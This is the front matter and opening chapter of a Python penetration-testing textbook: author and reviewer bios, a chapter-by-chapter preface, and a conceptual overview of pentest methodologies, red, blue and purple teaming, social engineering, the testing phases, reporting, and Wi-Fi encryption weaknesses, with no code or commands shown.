![](images/cover.jpg)

![Cover](images/cover.jpg)

Second Revised and Updated Edition 2024

First Edition 2022

Copyright © BPB Publications, India

ISBN: 978-93-55519-436

All Rights Reserved. No part of this publication may be reproduced, distributed or transmitted in any form or by any means or stored in a database or retrieval system, without the prior written permission of the publisher with the exception to the program listings which may be entered, stored and executed in a computer system, but they can not be reproduced by the means of publication, photocopy, recording, or by any electronic and mechanical means.

LIMITS OF LIABILITY AND DISCLAIMER OF WARRANTY

The information contained in this book is true to correct and the best of author’s and publisher’s knowledge. The author has made every effort to ensure the accuracy of these publications, but publisher cannot be held responsible for any loss or damage arising from any information in this book.

All trademarks referred to in the book are acknowledged as properties of their respective owners but BPB Publications cannot guarantee the accuracy of this information.

![](images/BPB_Catalogue_QR.png)

[www.bpbonline.com](https://www.bpbonline.com)

**Dedicated to**

My wife Faten Hmem
My father Mamdouh Elghaly
My daughter Elina Elghaly

# About the Author

Yehia Elghaly brings over 11 years of experience in offensive cybersecurity and red teaming. He has successfully led more than 200 projects across various sectors, including government, banking, telecommunications, aviation, oil & gas, education, construction, energy, healthcare, marine, ports & terminal, and critical country infrastructure systems. These projects were executed across diverse regions, including Asia, Europe, Africa, the Gulf, and Latin America.

Throughout his career, Yehia has held several prestigious positions, including Senior Penetration Testing Consultant and Security Researcher at DTS Solution Dubai, Group Manager of Cyber Security Assurance at DP World Dubai, and is currently serving as a Senior Consultant for the Red Team at CPX Abu Dhabi.

Yehia holds a Bachelor’s degree in Business Administration from The Open University Business School, UK, and a Master’s degree in Information Security and Digital Forensics from the University of East London, UK. He is the author of “Lean Penetration Testing with Python 3.x” and has published articles in renowned international cybersecurity magazines such as Hakin9 and Pentest. Yehia also has experience in exploitation development as he discovered 18+ CVE’s. His name has been mentioned in the Hall of Fame of many websites.

His research in offensive security has established him as a keynote speaker at numerous international cybersecurity conferences, including the Middle East Info Security Summit 2015, QuBit Conference 2016 and 2019, DefCamp 2016 and 2019, and Blackhat 2023\. Yehia also holds multiple cybersecurity certifications, underscoring his expertise and commitment to the field.

# About the Reviewer

Gjoko Krstic is a security engineer and vulnerability researcher, with a bachelor’s degree in Computer Systems and Networks, and various certifications specializing in cyber security. He has over 17 years of experience in security architecture, exploit development, reverse engineering, red teaming and penetration testing for various corporate and government organizations. Gjoko is the founder of Zero Science Lab, a Macedonian information security research and development laboratory, discovering and responsibly disclosing a wide range of vulnerabilities in commercial products. He is also the author of security research papers related to WAFs and BMS including embedded systems and a speaker at various conferences.

# Acknowledgement

I would like to express my sincere gratitude to all those who contributed to the completion of this book.

First and foremost, I extend my heartfelt appreciation to my wife, family and friends for their unwavering support and encouragement throughout this journey. Their love and encouragement have been a constant source of motivation.

I am immensely grateful to BPB Publications for their guidance and expertise in bringing this book to fruition. Their support and assistance were invaluable in navigating the complexities of the publishing process.

I would also like to acknowledge the reviewers, technical experts, and editors who provided valuable feedback and contributed to the refinement of this manuscript. Their insights and suggestions have significantly enhanced the quality of the book.

Last but not least, I want to express our gratitude to the readers who have shown interest in our book. Your support and encouragement have been deeply appreciated.

Thank you to everyone who has played a part in making this book a reality.

# Preface

Understanding and keeping up to date with cyber threats is essential for those who work or are interested in cybersecurity, especially the offensive cyber security. Using programming languages to create tools or scripts in different security assessments is also essential to discover different IT, IoT and OT systems and applications bugs. Using programming languages is mandatory for saving time and creating more efficient results during offensive cyber security assessment. Python3 is one of the top selected programming languages by the cybersecurity community that is being used by penetration testers, red teams, SOC analysis›s, and IT Administrators.

Comprising of fourteen insightful chapters, this book covers a wide range of topics starting from teaching the basics of Python3 and creating your first script, moving to creating advanced scripts and tools that used in many areas such as web applications, network, wireless networks, crypto and cracking, network monitoring, fuzzing and exploitation development, forensics, burp suite extensions and using ChatGPT to enhance your scripts.

The book not only focuses on the technical part but each chapter is also designed to commence with a theoretical foundation offering the readers a profound depth understanding systems, network, protocols, web applications. This offers the readers a deep understanding of the underlying principle of cybersecurity and the digital domain. The practical part in each chapter will start with creating basic scripts, giving the readers a solid practical foundation, and then moving forward to more advanced scripts.

This book is designed to cater to all undergraduate students, from diverse academic backgrounds, including computer science to information technology. Additionally, individuals who are new to offensive or defensive cyber security and those who are working as penetration testers, red team, IT administrators or SOC analysts, who can understand different attack tactics and techniques and learn how to defend against those attacks.

Through practical examples, comprehensive explanations, and a structured approach, this book aims to equip readers with a solid understanding to master Python3 to create advanced scripts and tools used in offensive security. Whether you are a novice or an experienced learner, we hope this book will serve as a valuable resource in your journey of exploring Python3 in cybersecurity.

[Chapter 1: Starting with Penetration Testing and Basic Python](#ch01.xhtml): This chapter provides an introduction to penetration testing methodologies, red team different activities, mobile application and wireless penetration testing types. It gives an introduction of the most famous tools used in penetration testers nowadays. The second part of the chapter will teach the basics of Python3 for those who are unfamiliar with programming languages, reaching to creating your first program with Python3.

[Chapter 2: Cracking with Python 3](#ch02.xhtml): This chapter at the beginning will provide learning about different types of crypto world, and the difference between encoding, encryption, hashing, and obfuscation. Then it will move to teach the readers about different types of credential attacks and when to use them. In the practical part it teaches how to create scripts that can generate usernames and passwords list, decrypt MD5, SHA1 and crack zip-protected files using Python3.

[Chapter 3: Service and Applications: Brute Forcing with Python](#ch03.xhtml): This chapter provides a practical experience of to how to create scripts that can crack different network protocols such as FTP, SMTP, SSH, and web application broken authentication along with how to add custom functions that can brute force different network protocols using wordlists.

[Chapter 4: Python Services Identifications: Ports and Banner](#ch04.xhtml): This chapter provides a deep learning of how ethernet networks operate, how communication takes place, and what the three-way handshake is. This should take us deeper inside IP, TCP, and UDP packet headers. Moving to teaching how wireless communication works by understanding the four-way handshake that wireless networks rely on. In the practical side it will teach how to create Python3 scripts, uncover different services and collect the banner information for each service. In addition to the way of using the socket library to conduct TCP and UDP scans, it will teach how to identify live hosts within the network and use the socket library to play with DNS.

[Chapter 5: Python Network Modules and Nmap](#ch05.xhtml): This chapter focuses on creating scripts that can perform port scanners using Python3 and namp libraries, identify banner grabbing, and discover live hosts using the socket library. Perform advanced network reconnaissance using a Python module such as Scapy and Nmap library, and build a packet from scratch using Scapy.

[Chapter 6: Network Monitoring with Python](#ch06.xhtml): This chapter will use Python3 but from the eye of the blue team’s perspective. It will start with teaching network monitoring and its importance. The chapter gives an introduction of what is SOC and its role inside the organization. In the practical part it teaches how to create scripts that can network monitoring using the socket and scapy library. The chapter teaches how to create scripts that can monitor HTTP and DNS and using scapy, along with how to create scripts that can analyze pcap file.

[Chapter 7: Attacking Wireless with Python](#ch07.xhtml): This chapter will start with an introduction 802.11 packet headers, how are the wireless connections happening in the background, the wireless frequency, and the channels moving to wireless BSSID and SSID, and ESSID and the purpose of each of them. The chapter will provide an introduction of different types of wireless encryptions and their weaknesses from an offensive perspective, how to crack the WEP encryption key and use the dictionary method to attack the WPA/WPA2 keys. The chapter teaches how to use the evil twin method to attack WPA/WPA2 and understand how KRACK occurs. In the practical part it will teach how to create scripts that can scan close networks and grab information like SSID, BSSID, channel, and encryption, send death packets which allows to disconnect clients from the access point and grant the 4-way handshake.

[Chapter 8: Analyze Web Applications with Python](#ch08.xhtml): This chapter will start with an introduction of different HTTP methods and how to create Python3 scripts using the HTTP methods like GET, POST, PUT.etc. The chapter will discuss Python modules (Beautiful Soup and Requests) and how to create a script using them to parse URLs from different web applications. The chapter will teach how to create scripts to extract cookies and live sessions from web applications. teaches how to use Python to extract images and documents from web applications, and how to use Python modules to extract image metadata like date and time, camera module, and geolocation. The chapter will include a section on how to use Python to scan the web application for hidden web directories using dictionary files, along with how to use the Scrapy module to parse URLs from dynamic web application pages.

[Chapter 9: Attacking Web Applications with Python](#ch09.xhtml): This chapter will focus on attacking web application. Starting with understanding of a variety of cybersecurity topics and methodologies. It will start with creating scripts that use Shodan, a powerful search engine used for security research, detailing how it operates and the methods for extracting critical data such as domains, IP addresses, and banners. The chapter delves into cross-site trace (XST) attacks, offering guidance on scripting to detect such vulnerabilities within web applications. The narrative then shifts to the identification of web application firewalls  (WAFs), discussing the use of different tools and scripting techniques for detection purposes. The chapter also covers the intricacies of cross-site scripting (XSS), including its various forms and scripting strategies to validate false positives. Additionally, it explores the open redirect vulnerability, showcasing how to uncover such flaws through Python programming. A section on bypassing firewalls introduces methods for payload encoding using diverse encoding techniques, enhancing the reader›s ability to navigate security measures. Lastly, the discussion on web logic vulnerabilities provides insights into their identification and exploitation, equipping readers with the necessary knowledge to address these security challenges effectively.

[Chapter 10: Exploit Development with Python](#ch10.xhtml): This chapter will start with comprehensive understanding of various foundational concepts in computer architecture and cybersecurity. First, you will learn about Intel›s CPU architecture, specifically the x86, and delve into the roles of its general-purpose and special-purpose registers, along with segment and EFLAGS registers, understanding their unique purposes. Additionally, it will explore the structure of Windows memory and how programs or processes are managed within memory, offering insight into the complex workings of computer systems. Further, the chapter will guide through critical system components like the Kernel, Process Environment Block (PEB), Thread Environment Block (TEB), Portable Executable (PE) formats, and dynamic-link libraries (DLLs), demystifying how these elements interact within a computing environment. It will also teach about the stack and heap, two fundamental data structures in programming, and how manipulation of the stack can be leveraged in various computing contexts. Moreover, it will grasp the concepts of big- and little-endian data formats, which are essential for understanding data representation and manipulation in exploit development. The chapter will culminate in teaching the basics of writing buffer overflow exploits, an essential skill in exploit development. Through hands-on practice, it will teach the mechanics behind exploiting software vulnerabilities and the various protections in place to mitigate such attacks.

[Chapter 11: Forensics with Python](#ch11.xhtml): This chapter will focus on forensics starting with teaching what is file analysis and how to extract different information from different file extensions. From network analysis, it will teach how to capture and dissect network traffic, perform packet analysis, and whip up network-based intrusion detection systems like a master. From memory analysis, it will dive into memory dumps to extract precious intel, detect nasty malware, and investigate memory-based attacks. Finally, it will teach how to perform disk analysis, such as recover deleted files, analyze disk images, and investigate file systems for evidence.

[Chapter 12: Python with Burp Suite](#ch12.xhtml): This chapter will focus on Burp Suite, the most used proxy tools for testing web applications. It will start with an introduction of Burp Suite features and extensions. Teaches to create scripts that can be attached to Burp Suite, and can detect cross-domain resource sharing, sensitive data exposure, and default credentials or pages. The chapter will teach how to create Python3 scripts working as burp suite extensions that can detect open redirect and cross-site scripting.

[Chapter 13: Fuzzing with Python](#ch13.xhtml): This chapter will focus on fuzzing, starting giving a comprehensive guide to the world of fuzzing. We will embark on a journey to explore the fundamentals of fuzzing, delve into various fuzzing techniques, and understand how Python can be leveraged to build effective fuzzing tools. The chapter will focus on the real world practical side and teaching how to create fuzzers targeting web applications and network protocols that will help to identify different bugs that will help testers to develop different exploits.

[Chapter 14: ChatGPT with Python](#ch14.xhtml): This chapter aims to provide a comprehensive guide on using ChatGPT with Python in offensive cyber security. It will teach how to use ChatGPT to generate and complete Python codes, enhance the quality and efficiency of Python code for effective tasks, and use ChatGPT effectively in ML projects. It will also teach how ChatGPT can be integrated with Python libraries and frameworks. Finally, it gives an understanding of the challenges and best practices in ChatGPT-Python integration.

# Code Bundle and Coloured Images

Please follow the link to download the

***Code Bundle*** and the ***Coloured Images*** of the book:

[https://rebrand.ly/a508f7](https://rebrand.ly/a508f7)

The code bundle for the book is also hosted on GitHub at GitHub Link :- [https://github.com/bpbpublications/Learn-Penetration-Testing-with-Python-3.x-2nd-Edition](https://github.com/bpbpublications/Learn-Penetration-Testing-with-Python-3.x-2nd-Edition). In case there’s an update to the code, it will be updated on the existing GitHub repository.

We have code bundles from our rich catalogue of books and videos available at [**https://github.com/bpbpublications**](https://github.com/bpbpublications). Check them out!

Errata

We take immense pride in our work at BPB Publications and follow best practices to ensure the accuracy of our content to provide with an indulging reading experience to our subscribers. Our readers are our mirrors, and we use their inputs to reflect and improve upon human errors, if any, that may have occurred during the publishing processes involved. To let us maintain the quality and help us reach out to any readers who might be having difficulties due to any unforeseen errors, please write to us at :

**[errata@bpbonline.com](mailto:errata@bpbonline.com)**

Your support, suggestions and feedbacks are highly appreciated by the BPB Publications’ Family.

**Join our book’s Discord space**

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 1Starting with Penetration Testing and Basic Python](#contents.xhtml_ch01a)

[Introduction](#contents.xhtml_sc2_1a)

Nowadays, cybersecurity is becoming a dire necessity due to the rise of cyber-attacks not only on an individual but also on corporate and government levels. Cyber-attacks have become more sophisticated and harder to detect. Ethical hackers may have different skills and may have followed different paths, but they all share one common skill: programming.

In the first part of this chapter, we will learn about the different penetration testing methodologies in use nowadays. We will also learn about wireless and mobile applications penetration testing and red teaming activities. We will familiarize ourselves with different tools used by ethical hackers.

If you are unfamiliar with the basics of Python programming, in the second part of this chapter, you will learn about the basics of Python programming and how to create your first program. If you already are a penetration tester, you can skip [Chapter 2](#ch02.xhtml), Cracking with Python, which will shed light on how to use Python in cracking.

NOTE: The offensive tools and programming scripts you will learn in this book can be used only in your local environment. Using offensive tools in a live environment like companies requires written permission from the entity. Always remember that penetration testing without permission from clients is illegal. Note: Tools and programming scripts in this book will be tested in a local environment. You need to set up your environment using virtualization as a first step. You can choose between VMWARE ([https://www.vmware.com/products/](https://www.vmware.com/products/)) or Oracle Virtual Box ([https://www.virtualbox.org](https://www.virtualbox.org)). In the second step, you must download and install an updated KALI Linux on a virtual machine from ([https://www.kali.org/downloads/](https://www.kali.org/downloads/)). Also, you need to install Windows on a virtual machine, preferably a Windows 10\. Ensure the two virtual machines are on the same IP range using (NAT or Bridged). If any other tools or software are required, they will be indicated when appropriate in the chapters.

[Structure](#contents.xhtml_sc2_2a)

In this chapter, we will cover the following topics:

*   Introducing penetration testing
*   Penetration testing types
*   Mobile application penetration testing
*   Penetration testing tools
*   The basics of Python 3
*   Python variables
*   Statements in Python 3
*   Operators in Python 3
*   Functions in Python 3
*   Classes, self, and detractors in Python 3

[Objectives](#contents.xhtml_sc2_3a)

When you complete the first part of this chapter, you will be able to understand different penetration testing methodologies and red teaming. You will also understand all the penetration testing phases. You will get practical knowledge of the most offensive tools used these days by ethical hackers.

When you complete the second part of this chapter, you will be writing your scripts using Python 3, in which you get the required programming skills to write advanced scripts in the coming chapters.

[Introducing penetration testing](#contents.xhtml_sc2_4a)

Penetration testing, pen testing, or ethical hacking all refer to the process of testing a computer system, network, web application, or wireless mobile application to find security holes or vulnerabilities that may be abused by malicious users or criminals to gain unauthorized access to a system. Malicious users are not only external users but can also be internal ones or employees; many reported incidents were from inside organizations. Penetration testers use their skills to prove the existence of security holes in different systems so they can fix those security holes and, consequently, prevent access to attackers who may abuse them.

Penetration testers usually have the knowledge and expertise to test different environments to discover security holes. This expertise and knowledge should contain at least one programming language, which makes them not fully dependent on existing tools, and of course, the deep knowledge of systems, networks, and web protocols.

However, knowing how to use different hacking tools and their limits, and how they work in the background is necessary, as most systems that are being tested are in production, so any mistakes will affect the client’s business. In the end, you can write everything.

Penetration testers should have mixed knowledge of how to use existing tools and the ability to write their scripts and programs. Depending only on existing tools to discover vulnerabilities is inefficient, as we have recently seen many private and governmental entities being attacked successfully despite penetration testing and red teaming assessments being carried out.

This is because many companies do not apply manual penetration testing that focuses on discovering vulnerabilities in application functionalities. Instead, they depend solely on vulnerability scanners, leading to inaccurate results and false positives.

The only systems not tested during operation are SCADA, which are systems used in countries’ infrastructures. The rationale is that any mistake or wrong packet sent while testing will cause a disaster. Since SCADA systems control oil and gas operations, water and electricity, nuclear powers, vessels, and so on. Therefore, governments often clone the operating system to allow the penetration testers to try to find potential vulnerabilities. Besides, updating and patching the vulnerabilities and replacing software or hardware is not easy as they require suspending certain production functions.

There are two types of penetration testing:

*   Automated: This is concerned with using different tools to discover existing vulnerabilities.
*   Manual: This is concerned with viewing the application manually without using the tools or scanners and trying to abuse the application’s functionality. Usually, manual testing is used in web applications and source code reviews.

[Exploits writing](#contents.xhtml_sc3_5a)

There is a common misunderstanding that penetration testers should be able to discover the zero-day vulnerability, which has a zero-day patch (that is, the vendor does not know about its existence). Usually, this type of vulnerability costs thousands of dollars in the black market. Penetration testers do not have to know how to discover zero days simply because it takes a very long time to them on software or hardware. However, the pen tester must know basic reverse engineering and exploitation development. In certain companies and governments, exploit writers and reverse engineers are hired to create cyber weapons for the government.

A lot of penetration testers do not discover zero-day vulnerabilities in client applications or networks simply because this requires lots of time and persistence. Usually, zero-day vulnerabilities are only discovered in governmental entities. They must know, however, how the memory works during a program’s execution. They should also be aware of the assembly languages to understand how to read programs from the debuggers and manipulate CPU registers which are small storage systems that store the programs’ data during execution. We are going to talk about this in [Chapter 10](#ch10.xhtml), Exploit Development with Python.

[Origin of the term hacking](#contents.xhtml_sc3_6a)

There is a huge misunderstanding about the term hacking. Hacking, in today’s world, is related to criminal activities like stealing money, fraud, or destroying a company’s system. This is particularly the case in the media. However, if we look at hacking from a cyber-security perspective, we realize that it is related to attacking systems to prove they are being vulnerable or exploitable, which is partly correct but not totally.

The term hacking came from MIT in 1955\. It started with a group calling themselves hackers who edited and modified train models and elaborated miniature buildings. Hacking originally referred to understanding a system so deeply that you can modify it or add functions to it. It is not only related to computers; for example, a person who modifies the mechanics of a car is known as a car hacker. Returning to the cybersecurity domain, if we apply the original meaning of the word hacking, we can see that penetration testers should fully understand how the application or system works, and then they will be able to find not only existing vulnerabilities but also logical ones. This is where the importance of manual penetration testing comes in handy.

[Vulnerability assessments](#contents.xhtml_sc3_7a)

A vulnerability assessment (VA) is the process of identifying vulnerabilities and security holes in systems, networks, and applications. The difference between VAs and penetration testing is that in a VA, you only identify the existence of the vulnerability without taking any further steps. For example, let us say that we have an FTP server in a system that is vulnerable to remote code execution due to a version that has not been updated. In a VA, you would identify the vulnerability by the FTP version number, or you can identify vulnerabilities based on known vulnerabilities or CVEs. For example, the famous (CVE-2017-0144) is the Eternal Blue vulnerability that targets SMB protocol, but you do not exploit that vulnerability. In penetration testing, however, you would exploit that FTP server to gain access to the system. You might also carry out an escalation of privileges and hash dumping or try to access other systems within the network, which is part of the post-exploitation process.

There is a misunderstanding that vulnerability assessments are carried out using only vulnerability scanners, which is inaccurate. Vulnerability scanners produce many false positives and false negatives. While they can provide a good starting point to indicate the most critical areas in a network, there are many blind spots that vulnerability scanners cannot see. There are also many different risk ratings in different vulnerability scanners. You may find that a vulnerability risk is rated as low in one scanner but medium in another, so we follow the international risk rating like security vulnerability database/information source (CVE) or Common Vulnerability Scoring System Version 3.1 Calculator (CVSS) [https://www.first.org/cvss/calculator/3.0](https://www.first.org/cvss/calculator/3.0). It is more important to consider the business risk and how it might affect the company.

[Red team assessments](#contents.xhtml_sc3_8a)

Red team assessments and penetration testing are almost the same, but they differ in their approach and their final goal. We know that penetration testing is a process that identifies and exploit vulnerabilities in the targeted system, network, or application. In penetration testing, you discover and exploit all the vulnerabilities that can be found on the target network, application, or the provided assets from the client. Also, you show how the exploitable vulnerabilities affect the client business, and you show how far the target network or application, or system is weak and needs to be patched or requires mitigation.

In the penetration testing process, the client provides the pen tester with the targeted scope of IP addresses or applications to be tested. In other situations, the client asks the pen tester to search for the published services over the internet and then confirm with the client what they have found.

In a red team assessment, however, the tester acts like a real criminal who wants to access a specific company, either through network access or physical access. Red teaming does not involve discovering all vulnerabilities, but instead, one or a few that help them to reach their goal. More methods are used during red teaming assessments, including social engineering, physical break-ins, bypassing monitoring systems, or attacking the internet wirelessly. In red teaming, there is no specific scope because the aim is simply to test the company’s incident response and the effectiveness of the detection of any malicious actions.

[Social engineering](#contents.xhtml_sc3_9a)

Social engineering is the art of manipulating people’s behavior to gain information or unauthorized physical access. Social engineering is different from scamming. The emails you receive that offer you $1 million from the prince of Nigeria are scams, not examples of social engineering. Social engineering is a combination of psychology (including micro-expressions, colors, and their effect on the subconscious, body, and eye language) and technology. It does not target stupidity, as many people think. Instead, it exploits ignorance or a lack of awareness. Without awareness, anyone can be vulnerable simply because human minds have characteristics such as trust, helpfulness, the tendency to make false assumptions, curiosity, fear, ignorance, sympathy, and so on. Attackers tend to prefer using social engineering over directly attacking networks for three main reasons: The investment required is low, the potential returns are high, and the possibility of causing a lot of damage.

There are many types of social engineering attacks:

*   Phishing: This is the most used technique of social engineering attack. With phishing, criminals create a blog or website that is like a company’s website and then send that fake website to employees, asking them for money or passwords. Emails tend to be sent to employees only after a lot of information has been gathered about the company, including the behavior of the employees. Most recent ransomware attacks are based on phishing.

    Phishing takes place in one of these three forms:

    *   Request: This is a type of email that is sent to you, asking you to send money offshore.
    *   Exploit: This is a type of email that has an attached exploit that targets a specific application.
    *   Credentials: This is a type of email that has a hyperlink asking you to enter passwords and usernames. This hyperlink tends to be a fake web page based on the victim’s company or banking website.
*   Vishing: This is a phishing attack but carried out over the phone instead of email. The attackers call employees, asking them for credentials or sensitive information.
*   Pretexting: In this case, the attacker impersonates someone who works in a bank, a security guard, or a technical support attendant who is approaching the employee to fix or check on something.
*   Tailgating: This involves following someone who is authorized to enter restricted areas.

In addition to the most common types of social engineering attacks that are previously mentioned, there are many more:

![](images/Figure_1.1.png)

Figure 1.1: Phishing attack phases

As we can see in [Figure 1.1](#ch01.xhtml_fig1-1), phishing attacks go through four phases:

*   Phase 1: Gathering a company’s marketing database, employees’ social media, online company websites, and clients.
*   Phase 2: Carefully selecting the most vulnerable targets, pretexting trusted individuals or company clients.
*   Phase 3: Sending emails to the selected targets manipulating their behaviors.
*   Phase 4: Receiving rewards, credentials, or sensitive information.

The main successful social engineering assessment is how far you gather information. The more we use smart OSNIT, the more we find vulnerable targets, which will deliver an accurate result.

[Physical assessments](#contents.xhtml_sc3_10a)

Physical assessments are a part of red teaming assessments, and they have two types: active and passive:

*   Active physical assessment: This simply involves testing a company’s incident response and detection effectiveness. The attacker tries to physically access a company’s restricted areas without authorization, simulate a real criminal, and obtain sensitive documents or equipment. It also involves using social engineering to manipulate the employees. The methods that are primarily used in active physical assessments are pretexting, tailgating, and vishing.
    *   Smishing: Here, the attacker sends a mobile text to security guards from a trusted number to remove the protection of a restricted area.
*   Passive physical security: In this kind of assessment, the pen tester evaluates the premise’s physical security by walking through a building and trying to detect any CCTV blind spots, which are areas that are not covered by CCTV. The tester also detects the absence of human elements, such as a lack of security guards. There is no break-in involved in this kind of assessment; it is more of an audit of the physical security status on the premises.

Inactive physical security, the red team uses social engineering techniques like (tailgating or pretexting) to break into organizations since human is the main element you need to consider when you secure an organization’s physical security.

You can learn more about social engineering and physical security through this link [https://www.social-engineer.org/](https://www.social-engineer.org/).

[Blue team assessments](#contents.xhtml_sc3_11a)

The blue team is like the red team in its attempt to detect vulnerabilities. However, they do not exploit these vulnerabilities; their job is to defend and patch the vulnerabilities by identifying the most recent attack techniques used by malicious attackers. They are responsible for implementing defenses such as an intrusion prevention system (IPS), an intrusion detection system (IDS), anti-virus (AV) protection, and a monitoring system so that they can detect any malicious activities inside the network. The blue team also uses security audit methods and monitoring logs. They apply denial of service attack (DDOS) tests and hardening techniques.

[Purple team assessments](#contents.xhtml_sc3_12a)

The purple team works alongside the blue and red teams to ensure the effectiveness of their activities and to ensure that they see the big picture of any company’s network. They make sure that the red team conducts all possible attack scenarios so that they can find any possible entry points into the network that could be exploited. They also work with the blue team to make sure they can detect the red team attacks through logs and monitoring. The purple team is also responsible for providing the employees with security awareness after analyzing the results from the red team assessment and ensuring that strong defenses have been applied successfully by the blue team, which improves the threat detection capabilities.

[Different assessment methodologies](#contents.xhtml_sc3_13a)

There are many types of penetration testing. All are useful, depending on your business needs. In this section, we will look at the purpose of each one of them:

![](images/Figure_1.2.png)

Figure 1.2: Different assessment methodologies

[Black box](#contents.xhtml_sc3_14a)

In the real world, when attempting to attack a company, if criminals do not have access to a person inside the company, they start gathering all the possible information about the company over the internet using websites, online network devices, market customers, and the social media profiles of the employees. After gathering all this information, they start to discover all potential existing vulnerabilities to exploit them.

This is how the black box technique works. The pen testers do not have any prior information about the company’s assets, IPs, networks, applications, or system architecture, so they must gather all required information on the internet. After that, they can start looking for any existing vulnerabilities. In some cases, sometimes the clients provide the targeted assets, like IPs or URLs, to the tester when they want to test only certain applications or systems, not all published assets, without providing any additional information about the type of environment of these assets.

[Gray box](#contents.xhtml_sc3_15a)

In that case, the pen testers have limited knowledge about the targeted network, or they might have an account with low privileges on the targeted network or the targeted application. The purpose of a grey box is to test if the company is well-protected from malicious internal users. The pen testers’ goal might be to escalate their privileges and try to be domain admin. Alternatively, they might have a low privilege on a specific application, and they might try to control the application with admin rights. The idea is to use these rights to gain access to the system that hosts the application to check the amount of damage an internal employee can cause to the company. The pen testers only have an Ethernet or WIFI connection and the scope assets.

[White box](#contents.xhtml_sc3_16a)

In this case, the pen testers have full access to the application’s source code or the network architecture, and they can see how the data is flowing. They aim to try to find potential weaknesses or damage that might happen if the data is leaked. This should give the company a clear vision of how the attacker will target different security layers.

In a white box assessment, the pen testers usually have domain admin privileges, as this allows them to find potential vulnerabilities in operating systems or network devices like switches or routers. The same method is applied in web applications. White box assessments are not limited to having credentials for a network or an application; sometimes, you must do a source code review and try to find potential bugs in the source code.

[Combined box testing](#contents.xhtml_sc3_17a)

In a real-life scenario, many clients ask for combined tests in phases over a limited period. For example, a client might ask the penetration tester to conduct black box testing for a certain scope and then conduct a grey box test on the same scope. The client might also want a social engineering test to be conducted parallel to the first phase and a mobile application test during the second phase. From my experience, 75% of clients conduct combined tests.

[Reverse engineering engagements](#contents.xhtml_sc3_18a)

Reversing can be part of penetration testing, but it is much rarer today. This process will be discussed further in [Chapter 10](#ch10.xhtml), Exploit Development with Python. Reverse engineering involves converting the software to ML and trying to find bugs that can lead to software protection being bypassed, such as serial checks or software activation processes. Reverse engineering is rare because it requires a long time to find a bug and requires a refined skill in assembly languages along with a very good understanding of CPU registers. It is also expensive to conduct reverse engineer engagement.

[Penetration testing phases](#contents.xhtml_sc3_19a)

Penetration testing has five phases to get effective results, as shown in the following figure:

![](images/Figure_1.3.png)

Figure 1.3: Penetration testing phases

However, experienced penetration testers may not follow these phases in that sequence as they spend a long time testing different environments; they may start intelligence gathering and then jump to exploitation.

[Intelligence gathering](#contents.xhtml_sc3_20a)

Information gathering or reconnaissance is the first phase of the penetration testing process that is focused on collecting information about the target website, network, or application. This information helps the pen-tester to understand the target and how it works.

There are two types of information gathering: Passive and active. Passive information gathering involves gathering information about the target without using any tools that can be detected by the company, such as using Google to gather all sub-domains of a target or online files and emails. Inactive information gathering, the tester can use tools such as gathering open ports and services being used by the target.

[Vulnerability analysis](#contents.xhtml_sc3_21a)

Vulnerability analysis is the second phase of penetration testing in which the pen-testers use tools to identify existing vulnerabilities in the target. Vulnerability analysis not only uses tools but also uses manual analysis, which requires skill and experience from the pen testers.

[Exploitation](#contents.xhtml_sc3_22a)

In this phase, the penetration testers try to exploit the vulnerabilities they found in the previous phase and gain access to the targeted network or application to prove the existence of the vulnerability.

[Post-exploitation](#contents.xhtml_sc3_23a)

Once the attackers are inside the targeted network, they try to use post-exploitation. This involves trying to escalate privileges, obtain a highly privileged account on the system, or collect saved passwords or other sensitive information that could lead to an attack on other systems or applications.

[Reporting](#contents.xhtml_sc3_24a)

Once the pen-testers have finished the Vulnerability Assessment and Penetration Testing (VAPT), they should put all the vulnerabilities that they discovered into one report so that the client can understand the potential risks in their network or application.

There are many different types of penetration testing reports, but there are a few common structures. The first structure is the executive summary which summarizes all the vulnerabilities that have been discovered, separated into the categories of high, medium, and low risk. There are no technical details in the executive summary, as it is aimed at the management to understand the business risks. The executive summary also contains graphs and charts and shows the scope that has been tested and the methodology that has been used during the penetration testing process.

The second structure is the technical structure, which explains all the discovered vulnerabilities in detail. It targets the technical team and the developers so they can understand the risks and how to mitigate them. Each vulnerability mentioned in the technical structure must come with a description, the impact, the mitigation method, and the proof of concept which proves the existence of the vulnerability:

![](images/Figure_1.4.png)

Figure 1.4: Sample penetration testing report

The final structure is an optional section from the offensive team that conducted the assessment. In this section, the offensive team may recommend certain actions based on their understanding of the system and the applications they have tested. It may also include points of strength they have seen in the applications, the systems they have tested, and the hacking scenarios they tried but did not work, so the client can understand the strengths and weaknesses of their environments.

[Penetration testing types](#contents.xhtml_sc2_25a)

There are other types of penetration testing tested in other areas such as wireless testing, mobile applications, client and server-side testing, which we will know in detail what each testing is doing and how the ethical hacker conduct the testing for each of them.

[Wireless testing](#contents.xhtml_sc3_26a)

Wireless access point testing is one of the most popular ways to access a network or an application. Through wireless entry points, hackers can exploit networks or applications and steal sensitive information. Recently, companies started to conduct Wi-Fi assessments to find any potential vulnerabilities, most of which are flaws in the Wi-Fi authentication mechanism. Internet wireless has different types of authentications, each with a different exploitation technique. These three types are: Wired Equivalent Privacy (WEP), Wi-Fi Protected Access (WPA), Wi-Fi Protected Access II (WPA2), and Wi-Fi Protected Access III (WPA3).

[WEP encryption](#contents.xhtml_sc3_27a)

When wireless internet was invented in the early nineties, security was not a big concern. The encryption used was WEP which has a lot of weaknesses simply because it uses Rivest Cipher 4 (RC4) 64-bit for encryption. We can separate into 24-bit for initialization vectors (IVs) to be random and 40-bit WEP key. WEP repeats the IVs every 6,000 frames, so if the attackers can capture enough of the IVs, they can decipher the key.

[WPA and WPA2 encryption](#contents.xhtml_sc3_28a)

802.11 wirelesses developed a new security standard which is WPA and WPA2\. WPA uses a pre-shared key (PSK), which is based on the Temporal Key Integrity Protocol (TKIP). On the enterprise level, authentication servers are used to generate keys and certificates which use a more stringent authentication (that is, Extensible Authentication Protocol (EAP)). WPA is also based on RC4.

WPA2, however, uses Advanced Encryption Standards (AES) and Counter Mode CBC-MAC Protocol (CCMP) for encryption as a replacement for RC4 and TKIP. Hackers use different methods to attack WPA and WPA2: Word-list attacks or Evil Twin attacks. Wordlist attacks allow the hacker to crack the Wi-Fi authentication based on password lists. Evil Twin is simply a phishing scam that works by disabling the real users to connect to the real access point and then creating a fake one but like the real access point with the same SSID name. The users, being tricked, authenticate on the fake access point, which allows the hacker to steal the Wi-Fi password.

